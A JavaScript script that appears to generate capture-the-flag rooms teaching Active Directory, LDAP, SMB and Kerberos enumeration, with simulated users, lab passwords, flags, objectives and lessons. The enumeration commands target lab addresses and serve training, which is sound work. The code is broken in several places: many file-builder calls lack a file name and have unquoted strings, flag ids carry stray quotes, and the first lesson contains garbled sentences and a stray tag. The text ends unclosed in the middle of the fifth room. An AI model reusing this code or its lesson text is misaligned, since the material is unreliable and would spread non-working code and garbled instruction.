// ============================================================================
// generate-batch4.mjs — Batch 4: Active Directory + Blue Team (10 rooms)
// Generates the full 8-file SDK room set under rooms/web/<slug>/
// ============================================================================
import { mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

const WEB_DIR = fileURLToPath(new URL('../rooms/web/', import.meta.url));

const yamlEsc = (s) =>
  String(s ?? '')
    .replace(/\\/g, '\\\\')
    .replace(/"/g, '\\"')
    .replace(/\n/g, '\\n')
    .replace(/\r/g, '\\r')
    .replace(/\t/g, '\\t');

function scalar(v) {
  if (v === null || v === undefined) return '~';
  if (typeof v === 'boolean' || typeof v === 'number') return String(v);
  const s = String(v);
  if (/^[A-Za-z_][A-Za-z0-9_]*$/.test(s)) return s;
  return '"' + s.replace(/\\/g, '\\\\').replace(/"/g, '\\"').replace(/\n/g, '\\n').replace(/\t/g, '\\t').replace(/\r/g, '') + '"';
}

function yamlify(value, indent) {
  const pad = ' '.repeat(indent);
  if (Array.isArray(value)) {
    if (!value.length) return `${pad}[]`;
    const lines = [];
    for (const item of value) {
      if (item !== null && typeof item === 'object') {
        const keys = Object.keys(item);
        if (!keys.length) { lines.push(`${pad}- {}`); continue; }
        lines.push(`${pad}- ${keys[0]}: ${scalar(item[keys[0]])}`);
        for (const k of keys.slice(1)) {
          const v = item[k];
          if (Array.isArray(v) || (v !== null && typeof v === 'object')) {
            lines.push(`${pad}  ${k}:`);
            lines.push(yamlify(v, pad.length + 4).trimStart());
          } else {
            lines.push(`${pad}  ${k}: ${scalar(v)}`);
          }
        }
      } else {
        lines.push(`${pad}- ${scalar(item)}`);
      }
    }
    return lines.join('\n');
  }
  if (value !== null && typeof value === 'object') {
    const keys = Object.keys(value);
    if (!keys.length) return `${pad}{}`;
    const lines = [];
    for (const k of keys) {
      const v = value[k];
      if (Array.isArray(v) || (v !== null && typeof v === 'object')) {
        lines.push(`${pad}${k}:`);
        lines.push(yamlify(v, pad.length + 2).trimStart());
      } else {
        lines.push(`${pad}${k}: ${scalar(v)}`);
      }
    }
    return lines.join('\n');
  }
  return `${pad}${scalar(value)}`;
}

// ---- filesystem helpers (return JS objects) --------------------------------
function fsFile(name, content, owner = 'root', group = 'root', mode = '644') {
  return { type: 'file', name, content, owner, group, mode };
}
function fsDir(name, children, owner = 'root', group = 'root', mode = '755') {
  return { type: 'directory', name, owner, group, mode, children: children ?? [] };
}

// ---- YAML file builders ----------------------------------------------------
function metadataYaml(room, totalPoints) {
  return `id: ${room.id}
name: "${yamlEsc(room.name)}"
slug: ${room.slug}
description: "${yamlEsc(room.desc)}"
difficulty: ${room.difficulty}
category: ${room.category}
estimatedMinutes: ${room.estMinutes}
points: ${totalPoints}
author: "Cyber Arena"
requiredSkills:
${room.skills.map((s) => `  - "${yamlEsc(s)}"`).join('\n')}
learningOutcomes:
${room.outcomes.map((o) => `  - "${yamlEsc(o)}"`).join('\n')}
`;
}

function objectivesYaml(objs) {
  return objs.map((o) => `- id: ${o.id}
  title: "${yamlEsc(o.title)}"
  description: "${yamlEsc(o.desc)}"
  type: ${o.type}
  target: "${yamlEsc(o.target)}"
  points: ${o.points}`).join('\n\n') + '\n';
}

function flagsYaml(flags) {
  return flags.map((f) => `- id: ${f.id}
  name: "${yamlEsc(f.name)}"
  value: "${yamlEsc(f.value)}"
  type: ${f.type ?? 'user'}
  points: ${f.points}
  location: "${yamlEsc(f.location)}"`).join('\n\n') + '\n';
}

function hintsYaml(hints) {
  return hints.map((h) => `- objectiveId: ${h.id}
  hints:
${h.hints.map((x) => `    - "${yamlEsc(x)}"`).join('\n')}
  cost: ${h.cost}`).join('\n\n') + '\n';
}

function vulnsYaml(vulns) {
  return vulns.map((v) => `- id: ${v.id}
  name: "${yamlEsc(v.name)}"
  description: "${yamlEsc(v.desc)}"
  severity: ${v.severity}
  category: ${v.category}
  location: "${yamlEsc(v.location)}"
  parameters: []
  prerequisites: []
  exploitAction: "${yamlEsc(v.exploitAction)}"
  flagId: ${v.flagId}`).join('\n\n') + '\n';
}

const TOOLS_AD = `allowed:
  - whoami
  - hostname
  - type
  - dir
  - ver
  - systeminfo
  - net
  - tasklist
  - ldapsearch
  - smbclient
  - smbmap
  - klist
  - kinit
  - su
  - echo
  - find
  - grep
  - strings
  - file
  - cat
  - clear
  - help
restricted:
  - rm
  - format
  - diskpart`;

const TOOLS_BLUETEAM = `allowed:
  - whoami
  - cat
  - ls
  - cd
  - pwd
  - grep
  - find
  - head
  - tail
  - wc
  - md5sum
  - sha1sum
  - sha256sum
  - strings
  - file
  - tshark
  - base64
  - uname
  - hostname
  - ps
  - echo
  - clear
  - help
restricted:
  - rm
  - dd
  - shutdown
  - reboot`;

function machineAsset(room) {
  return { type: 'directory', name: '/', permissions: { owner: 'root', group: 'root', mode: '755' }, children: room.fs.map((n) => n) };
}

function machineYaml(room) {
  const machine = {
    id: 'machine-' + room.host,
    name: `${room.name} Lab`,
    hostname: room.host,
    os: room.os,
    interfaces: [{ name: room.os === 'windows' ? 'Ethernet0' : 'eth0', ip: room.ip, netmask: '255.255.255.0' }],
    ports: room.ports,
    services: room.services,
    filesystem: machineAsset(room),
    users: room.users,
    databases: [],
    firewallRules: [],
    dns: room.dns ?? [],
    environment: { PATH: room.os === 'windows' ? 'C:\\Windows\\System32;C:\\Windows' : '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin' },
    installedApps: room.apps ?? ['openssh-server', 'vim'],
    enforcePermissions: room.enforcePermissions ?? false,
  };
  if (room.domain) machine.domain = room.domain;
  if (room.ldapEntries) machine.ldapEntries = room.ldapEntries;
  if (room.smbShares) machine.smbShares = room.smbShares;
  if (room.kerberos) machine.kerberos = room.kerberos;
  return yamlify(machine, 0) + '\n';
}

// ---- shared domain blocks --------------------------------------------------
const DOMAIN = {
  fqdn: 'ad.shieldcorp.local',
  netbios: 'SHIELDCORP',
  realm: 'AD.SHIELDCORP.LOCAL',
  dnsServers: ['10.10.40.10', '10.10.40.11'],
  domainController: '10.10.40.10',
  forestLevel: 'Windows Server 2016',
  functionalLevel: 'Windows Server 2016',
};
const KERB = { realm: 'AD.SHIELDCORP.LOCAL', kdc: 'dc01', ticketLifetime: '8h' };

function winUser(username, groups, pw) {
  return {
    username, uid: 1000, gid: 1000,
    homeDirectory: `/Users/${username}`,
    shell: 'cmd',
    password: pw ?? 'password123',
    isSudo: false,
    groups,
    environment: {},
  };
}
function linUser(username, groups, pw) {
  return {
    username, uid: 1000, gid: 1000,
    homeDirectory: `/home/${username}`,
    shell: '/bin/bash',
    password: pw ?? 'password123',
    isSudo: false,
    groups,
    environment: {},
  };
}

// ============================================================================
// ROOM DEFINITIONS
// ============================================================================

const FL = (x) => `CA{${x}}`;
const FLAGS = FL;

const rooms = [
  // ===========================================================================
  // 1. Active Directory Fundamentals
  // ===========================================================================
  {
    slug: 'active-directory-fundamentals', id: 'room-active-directory-fundamentals', name: 'Active Directory Fundamentals',
    host: 'dc01', ip: '10.10.40.10', os: 'windows', difficulty: 'easy', category: 'windows',
    estMinutes: 30,
    desc: 'Meet the directory service that runs most corporate networks. Learn about domains, forests, the domain controller, objects, and how organizational units structure a domain, then read your first AD flag.',
    skills: ['None — a Windows intro'],
    outcomes: ['Explain what Active Directory is and why it exists', 'Identify domain objects and the domain controller', 'Use core Windows / domain tools', 'Locate and read files on a domain member'],
    domain: DOMAIN,
    dns: [{ hostname: 'dc01.ad.shieldcorp.local', ip: '10.10.40.10', recordType: 'A' }, { hostname: 'ad.shieldcorp.local', ip: '10.10.40.10', recordType: 'A' }],
    ports: [{ number: 389, protocol: 'tcp', state: 'open', service: 'ldap', version: '389' }, { number: 445, protocol: 'tcp', state: 'open', service: 'microsoft-ds', version: '' }, { number: 88, protocol: 'tcp', state: 'open', service: 'kerberos' }],
    services: [],
    users: [winUser('analyst', ['Domain Users'], 'Analyst123!'), winUser('corpadmin', ['Domain Admins'], 'C0rp_Adm1n!'), winUser('Administrator', ['Domain Admins', 'Administrators'], 'P@ssw0rd_2019')],
    fs: [
      fsDir('Users', [
        fsDir('analyst', [
          fsDir('Documents', [
            fsFile('ad-notes.txt', 'Active Directory (AD) is Microsoft\'s directory service. It stores users, computers, groups, and policies as OBJECTS in a tree called the domain. The domain controller (DC) authenticates logons and enforces group scilber.\n\nRun whoami, hostname, systeminfo, and net user to orient yourself, then read the flag file.', 'analyst', 'Domain Users', '644'),
            fsFile(You are on the corporate domain.\n${FL('ad_fundamentals')}, 'analyst', 'Domain Users', '644'),
          ], 'analyst', 'Domain Users', '755'),
        ], 'analyst', 'Domain Users', '755'),
      ]),
    ],
    flags: [{ id: '"flag-ad-fund"', name: 'AD Fundamentals', value: FL('ad_fundamentals'), type: 'user', points: 40, location: '/Users/analyst/Documents/flag.txt' }],
    objectives: [
      { id: 'obj-whoami', title: 'Verify your domain account', desc: 'Run whoami to confirm you are logged in to the domain.', type: 'command-executed', target: 'whoami', points: 20 },
      { id: 'obj-host', title: 'Identify the host', desc: 'Run hostname to confirm the machine.', type: 'command-executed', target: 'hostname', points: 20 },
      { id: 'obj-sys', title: 'Read system information', desc: 'Run systeminfo to identify the machine.', type: 'command-executed', target: 'systeminfo', points: 20 },
      { id: 'obj-netuser', title: 'List user accounts', desc: 'Run net user to see domain accounts.', type: 'command-executed', target: 'net user', points: 20 },
      { id: 'obj-read', title: 'Read the AD primer', desc: 'Read the AD notes file.', type: 'command-executed', target: 'type /Users/analyst/Documents/ad-notes.txt', points: 20 },
      { id: 'obj-flag', title: 'Capture the user flag', desc: 'Read the flag file.', type: 'command-executed', target: 'type /Users/analyst/Documents/flag.txt', points: 30 },
    ],
    hints: [
      { id: 'obj-whoami', hints: ['Try: whoami'], cost: 1 },
      { id: 'obj-read', hints: ['type /Users/analyst/Documents/ad-notes.txt'], cost: 1 },
    ],
    vulns: [],
    flagsKey: 'flag_ad_fund',
    lesson: `# Active Directory Fundamentals

Active Directory is the directory service behind most corporate Windows networks. It stores
*objects* — users, computers, groups, and policies — in a central, searchable repository. A
**domain controller** authenticates every logon and enforces the domain's group policies.

## Core ideas

- **Domain** — the security boundary and namespace (e.g. \`ad.shieldcorp.local\`).
- **Objects** are addressed by Distinguished Names (DN), e.g. \`CN=analyst,CN=Users,DC=ad,DC=shieldcorp,DC=local\`.
- **Groups** collect users: \`Domain Users\`, \`Domain Admins\`, \`Account Operators\`.
- The **krbtgt**, **netbios**, and **realm** names are the Kerberos heartbeat of the domain.

## Exercises

1. \`whoami\` — which domain account are you?
2. \`hostname\` and \`systeminfo\` — identify the machine.
3. \`net user\` — list the accounts.
4. \`type /Users/analyst/Documents/flag.txt\` — capture the flag.

## Remediation

Keep the domain tightly governed: least privilege for service accounts, monitor the DC, and
never walk credentials in cleartext files on <filesystemArbitrary />

sessions, doc files, or shares.

bend, never harass, be precise, and above all — do it with joy, because the flag simply replies,
"very well drawn, bravo!"`,
  },

  // ===========================================================================
  // 2. LDAP Enumeration
  // ===========================================================================
  {
    slug: 'ldap-enumeration', id: 'room-ldap-enumeration', name: 'LDAP Enumeration',
    host: 'dc01', ip: '10.10.40.11', os: 'windows', difficulty: 'easy', category: 'windows',
    estMinutes: 35,
    desc: 'Active Directory exposes a rich LDAP directory. Learn to query it with ldapsearch, list users, groups, and service accounts, and mine attributes for clues.',
    skills: ['AD Objects', 'LDAP Queries'],
    outcomes: ['Understand the LDAP schema of AD objects', 'Build base DN and filter queries', 'Enumerate users, groups, and service accounts', 'Extract secrets from object attributes'],
    domain: DOMAIN,
    dns: [{ hostname: 'dc01', ip: '10.10.40.11', recordType: 'A' }, { hostname: 'ad.shieldcorp.local', ip: '10.10.40.11', recordType: 'A' }],
    ports: [{ number: 389, protocol: 'tcp', state: 'open', service: 'ldap', version: '389' }, { number: 445, protocol: 'tcp', state: 'open', service: 'microsoft-ds' }, { number: 88, protocol: 'tcp', state: 'open', service: 'kerberos' }],
    services: [],
    users: [winUser('analyst', ['Domain Users'], 'Analyst123!'), winUser('svc-ldap', ['Service Accounts'], 'Ldap_Svc_2024'), winUser('db-svc', ['Service Accounts'], 'Db_2024'), winUser('corpadmin', ['Domain Admins'], 'C0rp_Adm1n!'), winUser('webapp', ['Service Accounts'], 'Web_App_2024')],
    fs: [
      fsDir('Users', [
        fsDir('analyst', [
          fsDir('Documents', [
            fsFile('ldap-notes.txt', 'LDAP organizes AD objects in a tree. Base DN example: dc=ad,dc=shieldcorp,dc=local. Filters like (objectClass=user), (sAMAccountName=*), (memberOf=CN=Domain Admins,...) select objects. Service accounts can hide clues in the description attribute.\n', 'analyst', 'Domain Users', '644'),
            fsFile(Directory spelunking pays.\n${FLAGS('ldap_enumeration')}, 'analyst', 'Domain Users', '644'),
          ], 'analyst', 'Domain Users', '755'),
        ], 'analyst', 'Domain Users', '755'),
      ]),
    ],
    ldapEntries: [
      { dn: 'CN=analyst,CN=Users,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'person', 'user'], attributes: { samaccountname: 'analyst', memberof: 'CN=Domain Users,CN=Users,DC=ad,DC=shieldcorp,DC=local' } },
      { dn: 'CN=svc-ldap,OU=Service Accounts,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'person', 'user'], attributes: { samaccountname: 'svc-ldap', description: `Service account for directory sync. Backup secret: ${FLAGS('ldap_service')}` } },
      { dn: 'CN=db-svc,OU=Service Accounts,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'person', 'user'], attributes: { samaccountname: 'db-svc', description: 'DB service. Secret in note: endpoint local:5432.' } },
      { dn: 'CN=corpadmin,CN=Users,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'person', 'user'], attributes: { samaccountname: 'corpadmin', memberof: 'CN=Domain Admins,CN=Users,DC=ad,DC=shieldcorp,DC=local', description: 'Domain administrator. High privilege account.' } },
      { dn: 'CN=Domain Admins,CN=Users,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'group'], attributes: { cn: 'Domain Admins', member: 'CN=corpadmin,CN=Users,DC=ad,DC=shieldcorp,DC=local' } },
      { dn: 'CN=WebTeam,CN=Users,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'group'], attributes: { cn: 'WebTeam', member: 'CN=analyst,CN=Users,DC=ad,DC=shieldcorp,DC=local' } },
    ],
    smbShares: [],
    kerberos: KERB,
    flags: [
      { id: '"flag-ldap-std"', name: 'LDAP standards', value: FLAGS('ldap_enumeration'), type: 'user', points: 45, location: '/Users/analyst/Documents/flag.txt' },
      { id: '"flag-ldap-svc"', name: 'Service account clue', value: FLAGS('ldap_service'), type: 'user', points: 45, location: 'LDAP svc-ldap description' },
    ],
    objectives: [
      { id: 'obj-ldap-base', title: 'Base query', desc: 'Run ldapsearch against the base DN.', type: 'command-executed', target: 'ldapsearch -x -b "dc=ad,dc=shieldcorp,dc=local"', points: 30 },
      { id: 'obj-ldap-users', title: 'List user objects', desc: 'Query for user objects.', type: 'command-executed', target: 'ldapsearch -x "(objectClass=user)"', points: 30 },
      { id: 'obj-ldap-svc', title: 'Find the service accounts', desc: 'Query for the Service Accounts OU.', type: 'command-executed', target: 'ldapsearch -x "(ou=Service Accounts)"', points: 30 },
      { id: 'obj-ldap-admin', title: 'Enumerate a Domain Admin', desc: 'Find which account is in Domain Admins.', type: 'command-executed', target: 'ldapsearch -x "(memberOf=cn=Domain Admins,cn=Users,dc=ad,dc=shieldcorp,dc=local)"', points: 30 },
      { id: 'obj-ldap-capture', title: 'Read the service clue', desc: 'Pull the description of svc-ldap.', type: 'command-executed', target: 'ldapsearch -x "(sAMAccountName=svc-ldap)"', points: 30 },
      { id: 'obj-ldap-flag', title: 'Read your local flag', desc: 'Read the analyst flag.', type: 'command-executed', target: 'type /Users/analyst/Documents/flag.txt', points: 30 },
    ],
    hints: [
      { id: 'obj-ldap-base', hints: ['ldapsearch -x -b "dc=ad,dc=shieldcorp,dc=local"'], cost: 1 },
      { id: 'obj-ldap-svc', hints: ['ldapsearch -x "(ou=Service Accounts)"'], cost: 1 },
      { id: 'obj-ldap-admin', hints: ['Filter with memberOf CN=Domain Admins.'], cost: 1 },
    ],
    vulns: [],
    lesson: `# LDAP Enumeration

LDAP (Lightweight Directory Access Protocol) is how AD exposes its object tree on port 389.
**ldapsearch** \`-x\` (simple auth) with a **base DN** and an **LDAP filter** selects objects.

## Filter cheatsheet

- \`(objectClass=user)\` — user objects
- \`(ou=Service Accounts)\` — entries under an OU
- \`(memberOf=cn=Domain Admins,...)\` — group membership
- \`(sAMAccountName=svc-ldap)\` — one account

## Approach

1. Base query to observe.
2. Enumerate users & groups.
3. Inspect service-account attributes; they often leak what admins forgot.
4. Capture the service account flag.`,
  },

  // ===========================================================================
  // 3. SMB Authentication & Shares
  // ===========================================================================
  {
    slug: 'smb-authentication', id: 'room-smb-authentication', name: 'SMB Authentication & Shares',
    host: 'file01', ip: '10.10.40.12', os: 'windows', difficulty: 'medium', category: 'windows',
    estMinutes: 40,
    desc: 'SMB shares are the lifeblood of corporate file sharing — and a goldmine when misconfigured. Enumerate shares, connect as a user, download restricted files, and hunt for the admin share.',
    skills: ['SMB', 'Share Enumeration', 'Access Controls'],
    outcomes: ['Enumerate SMB shares with smbclient and smbmap', 'Authenticate to shares as a domain user', 'Understand access-control restrictions on shares', 'Use privileged credentials to read protected shares'],
    domain: DOMAIN,
    dns: [{ hostname: 'file01', ip: '10.10.40.12', recordType: 'A' }, { hostname: 'ad.shieldcorp.local', ip: '10.10.40.10', recordType: 'A' }],
    ports: [{ number: 445, protocol: 'tcp', state: 'open', service: 'microsoft-ds', version: '10.0.19041' }, { number: 139, protocol: 'tcp', state: 'open', service: 'netbios-ssn' }, { number: 88, protocol: 'tcp', state: 'open', service: 'kerberos' }],
    services: [],
    users: [winUser('analyst', ['Domain Users'], 'Analyst123!'), winUser('corpadmin', ['Domain Admins'], 'C0rp_Adm1n!')],
    smbShares: [
      { name: 'PublicShare', host: 'file01', access: ['Everyone'], files: [{ name: 'announcement.txt', content: 'Welcome to the corporate file server.\nPublic materials live here; everyone may read.\n' }] },
      { name: 'ITNotes', host: 'file01', access: ['IT Ops'], files: [{ name: 'handoff.txt', content: 'IT ops handoff notes. The domain admin account password is handled by corpadmin only.\n' }] },
      { name: 'DevShare', host: 'file01', access: ['Domain Users'], files: [{ name: 'build-notes.txt', content: 'Build pipeline notes. Do not store credentials in shares.\n' }] },
      { name: 'AdminShare', host: 'file01', access: ['Domain Admins'], files: [{ name: 'root.txt', content: `Only a Domain Admin reaches this flag.\n${FLAGS('smb_admin')}` }] },
    ],
    ldapEntries: [],
    kerberos: KERB,
    fs: [
      fsDir('Users', [
        fsDir('analyst', [
          fsDir('Documents', [
            fsFile('share-notes.txt', 'SMB shares appear as \\\\server\\share. smbclient lists (-L), connects (//server/share), and fetches files with -c "get <file>". smbmap -H <host> maps which shares the current user can reach. Access is enforced by share ACLs.\n', 'analyst', 'Domain Users', '644'),
            fsFile(You have domain credentials.\n${FLAGS('smb_user')}, 'analyst', 'Domain Users', '644'),
          ], 'analyst', 'Domain Users', '755'),
        ], 'analyst', 'Domain Users', '755'),
      ]),
    ],
    flags: [
      { id: '"flag-smb-user"', name: 'Domain user', value: FLAGS('smb_user'), type: 'user', points: 40, location: '/Users/analyst/Documents/user.txt' },
      { id: '"flag-smb-admin"', name: 'Domain admin', value: FLAGS('smb_admin'), type: 'user', points: 60, location: 'AdminShare root.txt' },
    ],
    objectives: [
      { id: 'obj-smb-list', title: 'Enumerate the shares', desc: 'List the SMB shares on the file server.', type: 'command-executed', target: 'smbclient -L //10.10.40.12', points: 30 },
      { id: 'obj-smb-connect', title: 'Open the public share', desc: 'Connect to PublicShare.', type: 'command-executed', target: 'smbclient //10.10.40.12/PublicShare', points: 30 },
      { id: 'obj-smb-map', title: 'Map the shares', desc: 'Use smbmap to show which shares your account can see.', type: 'command-executed', target: 'smbmap -H 10.10.40.12', points: 30 },
      { id: 'obj-smb-get', title: 'Download a file', desc: 'Fetch announcement.txt from PublicShare.', type: 'command-executed', target: 'smbclient //10.10.40.12/PublicShare -c "get announcement.txt"', points: 30 },
      { id: 'obj-smb-admin', title: 'Read the admin share', desc: 'As corpadmin, retrieve root.txt from AdminShare.', type: 'command-executed', target: 'smbclient //10.10.40.12/AdminShare -U corpadmin -c "get root.txt"', points: 60 },
    ],
    hints: [
      { id: 'obj-smb-list', hints: ['smbclient -L //10.10.40.12'], cost: 1 },
      { id: 'obj-smb-admin', hints: ['The admin share is restricted to Domain Admins. Connect as corpadmin: smbclient //10.10.40.12/AdminShare -U corpadmin'], cost: 2 },
    ],
    vulns: [],
    lesson: `# SMB Authentication & Shares

SMB/NetBIOS on ports 445/139 lets Windows share folders. Attackers first **enumerate** shares, then
**authenticate**, then **read** files using the user's effective ACLs.

- \`smbclient -L //host\` — list shares
- \`smbclient //host/share -U user\` — open a share
- \`-c "get <file>"\` — fetch a file in one command
- \`smbmap -H host\` — map which shares you can access

## Principles

- Share ACLs and file ACLs both matter.
- **Everyone** shares are open to all; never store internal material there.
- Grant **least privilege**; keep admin shares restricted to Domain Admins.`,
  },

  // ===========================================================================
  // 4. Kerberos Fundamentals
  // ===========================================================================
  {
    slug: 'kerberos-fundamentals', id: 'room-kerberos-fundamentals', name: 'Kerberos Fundamentals',
    host: 'auth01', ip: '10.10.40.13', os: 'windows', difficulty: 'medium', category: 'windows',
    estMinutes: 35,
    desc: 'Kerberos is the authentication protocol behind every AD domain. Request a ticket, inspect it with klist, and use your valid ticket to access a protected vault.',
    skills: ['Kerberos', 'Tickets', 'KDC'],
    outcomes: ['Explain the roles of the KDC, TGT, and service tickets', 'Request tickets with kinit', 'Inspect the cache with klist', 'Use a valid ticket to reach a protected share'],
    domain: DOMAIN,
    dns: [{ hostname: 'auth01', ip: '10.10.40.13', recordType: 'A' }, { hostname: 'dc01', ip: '10.10.40.10', recordType: 'A' }],
    ports: [{ number: 88, protocol: 'tcp', state: 'open', service: 'kerberos', version: 'Kerberos 5' }, { number: 389, protocol: 'tcp', state: 'open', service: 'ldap' }, { number: 445, protocol: 'tcp', state: 'open', service: 'microsoft-ds' }],
    services: [],
    users: [winUser('analyst', ['Domain Users'], 'Analyst123!'), winUser('corpadmin', ['Domain Admins'], 'C0rp_Adm1n!')],
    smbShares: [
      { name: 'SecretVault', host: 'auth01', access: ['protected'], files: [{ name: 'vault-seal.txt', content: `The seal opens only with a valid ticket.\n${FLAGS('kerberos_vault')}` }] },
    ],
    ldapEntries: [],
    kerberos: KERB,
    fs: [
      fsDir('Users', [
        fsDir('analyst', [
          fsDir('Documents', [
            fsFile('krb-notes.txt', 'Kerberos: a user requests a Ticket-Granting Ticket (TGT) from the Authentication Server, then exchanges it for a service ticket from the Ticket-Granting Service. kinit principal requests a TGT (prompts for the password); klist shows your cache. The service ticket proves who you are.\n', 'analyst', 'Domain Users', '644'),
            fsFile(Tickets are the currency of the domain.\n${FLAGS('kerberos_basic')}, 'analyst', 'Domain Users', '644'),
          ], 'analyst', 'Domain Users', '755'),
        ], 'analyst', 'Domain Users', '755'),
      ]),
    ],
    flags: [
      { id: '"flag-kerb-basic"', name: 'Kerberos basics', value: FLAGS('kerberos_basic'), type: 'user', points: 40, location: '/Users/analyst/Documents/flag.txt' },
      { id: '"flag-kerb-vault"', name: 'Sealed vault', value: FLAGS('kerberos_vault'), type: 'user', points: 60, location: 'SecretVault vault-seal.txt' },
    ],
    objectives: [
      { id: 'obj-kerb-klist', title: 'Check for a ticket', desc: 'Inspect your ticket cache with klist.', type: 'command-executed', target: 'klist', points: 30 },
      { id: 'obj-kerb-kinit', title: 'Request a ticket', desc: 'Initialize a Kerberos ticket for analyst.', type: 'command-executed', target: 'kinit analyst@AD.SHIELDCORP.LOCAL', points: 40 },
      { id: 'obj-kerb-klist2', title: 'Verify the ticket', desc: 'Run klist again to confirm the TGT.', type: 'command-executed', target: 'klist', points: 30 },
      { id: 'obj-kerb-vault', title: 'Open the vault', desc: 'Use your valid ticket to access SecretVault.', type: 'command-executed', target: 'smbclient //10.10.40.13/SecretVault', points: 40 },
      { id: 'obj-kerb-seal', title: 'Read the seal', desc: 'Download vault-seal.txt.', type: 'command-executed', target: 'smbclient //10.10.40.13/SecretVault -c "get vault-seal.txt"', points: 40 },
    ],
    hints: [
      { id: 'obj-kerb-kinit', hints: ['kinit analyst@AD.SHIELDCORP.LOCAL'], cost: 1 },
      { id: 'obj-kerb-vault', hints: ['SecretVault requires a valid ticket. Run kinit first, then connect.'], cost: 1 },
    ],
    vulns: [],
    lesson: `# Kerberos Fundamentals

Kerberos is AD's default authentication protocol. The **KDC** (Key Distribution Center) — the DC —
issues tickets.

## The dance

1. **AS-REQ**: user asks the Authentication Server for a TGT using their password-derived key.
2. **TGT** is returned (Ticket-Granting Ticket).
3. **TGS**: the user presents the TGT to the Ticket-Granting Service for a service ticket.
4. The service ticket authorizes access to a resource.

\`kinit principal\` requests a TGT and stores it; \`klist\` shows the cache. A **valid ticket** is what
opens the protected vault here.`,
  },

  // ===========================================================================
  // 5. Domain Enumeration Challenge
  // ===========================================================================
  {
    slug: 'domain-enumeration-challenge', id: 'room-domain-enumeration-challenge', name: 'Domain Enumeration Challenge',
    host: 'ops01', ip: '10.10.40.14', os: 'windows', difficulty: 'hard', category: 'windows',
    estMinutes: 45,
    desc: 'A guided domain assessment. Enumerate the directory, map users and groups, examine shares, and pivot from a regular user to a backup account to reach the admin flag.',
    skills: ['LDAP', 'SMB', 'Kerberos', 'Pivoting'],
    outcomes: ['Chain LDAP, SMB, and Kerberos enumeration', 'Triangulate an account from multiple sources', 'Pivot between accounts with new credentials', 'Synthesize a full domain picture'],
    domain: DOMAIN,
    dns: [{ hostname: 'ops01', ip: '10.10.40.14', recordType: 'A' }, { hostname: 'dc01', ip: '10.10.40.10', recordType: 'A' }],
    ports: [{ number: 445, protocol: 'tcp', state: 'open', service: 'microsoft-ds' }, { number: 389, protocol: 'tcp', state: 'open', service: 'ldap' }, { number: 88, protocol: 'tcp', state: 'open', service: 'kerberos' }],
    services: [],
    users: [winUser('ops', ['Domain Users'], 'Ops2026!'), winUser('backup', ['Domain Users'], 'b4ckup_Pw!'), winUser('corpadmin', ['Domain Admins'], 'C0rp_Adm1n!')],
    smbShares: [
      { name: 'SharedOps', host: 'ops01', access: ['Domain Users'], files: [{ name: 'ops-log.txt', content: 'Ops log. The backup service account (username backup) manages the nightly archive and can read the BackupStore.\n' }] },
      { name: 'BackupStore', host: 'ops01', access: ['backup'], files: [{ name: 'backup.txt', content: `Backup account secret: ${FLAGS('domain_backup')}` }] },
      { name: 'AdminsOnly', host: 'ops01', access: ['Domain Admins'], files: [{ name: 'root.txt', content: `Domain admin flag.\n${FLAGS('domain_root')}` }] },
    ],
    ldapEntries: [
      { dn: 'CN=ops,CN=Users,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'person', 'user'], attributes: { samaccountname: 'ops', memberof: 'CN=Domain Users,CN=Users,DC=ad,DC=shieldcorp,DC=local' } },
      { dn: 'CN=backup,CN=Users,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'person', 'user'], attributes: { samaccountname: 'backup', description: 'Nightly archive automation. Access to BackupStore.' } },
      { dn: 'CN=corpadmin,CN=Users,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'person', 'user'], attributes: { samaccountname: 'corpadmin', memberof: 'CN=Domain Admins,CN=Users,DC=ad,DC=shieldcorp,DC=local' } },
      { dn: 'CN=Domain Admins,CN=Users,DC=ad,DC=shieldcorp,DC=local', objectClass: ['top', 'group'], attributes: { cn: 'Domain Admins', member: 'CN=corpadmin,CN=Users,DC=ad,DC=shieldcorp,DC=local' } },
    ],
    kerberos: KERB,
    fs: [
      fsDir('Users', [
        fsDir('ops', [
          fsDir('Documents', [
            fsFile('domain-notes.txt', 'Enumerate the domain: LDAP for names and groups, SMB for shares, Kerberos for tickets. The backup service account appears in both LDAP and the ops log.\n', 'ops', 'Domain Users', '644'),
          ], 'ops', 'Domain Users', '755'),
          fsDir('Desktop', [
            fsFile(Domain enumeration complete.\n${FLAGS('domain_user')}, 'ops', 'Domain Users', '644'),
          ], 'ops', 'Domain Users', '755'),
        ], 'ops', 'Domain Users', '755'),
      ]),
    ],
    flags: [
      { id: '"flag-dom-user"', name: 'Domain user', value: FLAGS('domain_user'), type: 'user', points: 50, location: '/Users/ops/Desktop/flag.txt' },
      { id: '"flag-dom-backup"', name: 'Backup account', value: FLAGS('domain_backup'), type: 'user', points: 60, location: 'BackupStore backup.txt' },
      { id: '"flag-dom-root"', name: 'Root access', value: FLAGS('domain_root'), type: 'user', points: 80, location: 'AdminsOnly root.txt' },
    ],
    objectives: [
      { id: 'obj-dom-ldap', title: 'Enumerate the directory', desc: 'Query for user objects with ldapsearch.', type: 'command-executed', target: 'ldapsearch -x "(objectClass=user)"', points: 30 },
      { id: 'obj-dom-share', title: 'Open the ops share', desc: 'Connect to SharedOps.', type: 'command-executed', target: 'smbclient //10.10.40.14/SharedOps', points: 30 },
      { id: 'obj-dom-log', title: 'Read the ops log', desc: 'Download ops-log.txt.', type: 'command-executed', target: 'smbclient //10.10.40.14/SharedOps -c "get ops-log.txt"', points: 30 },
      { id: 'obj-dom-backup', title: 'Open the backup store', desc: 'Connect to BackupStore using the backup account.', type: 'command-executed', target: 'smbclient //10.10.40.14/BackupStore -U backup', points: 60 },
      { id: 'obj-dom-backupget', title: 'Extract the backup secret', desc: 'Download backup.txt.', type: 'command-executed', target: 'smbclient //10.10.40.14/BackupStore -U backup -c "get backup.txt"', points: 60 },
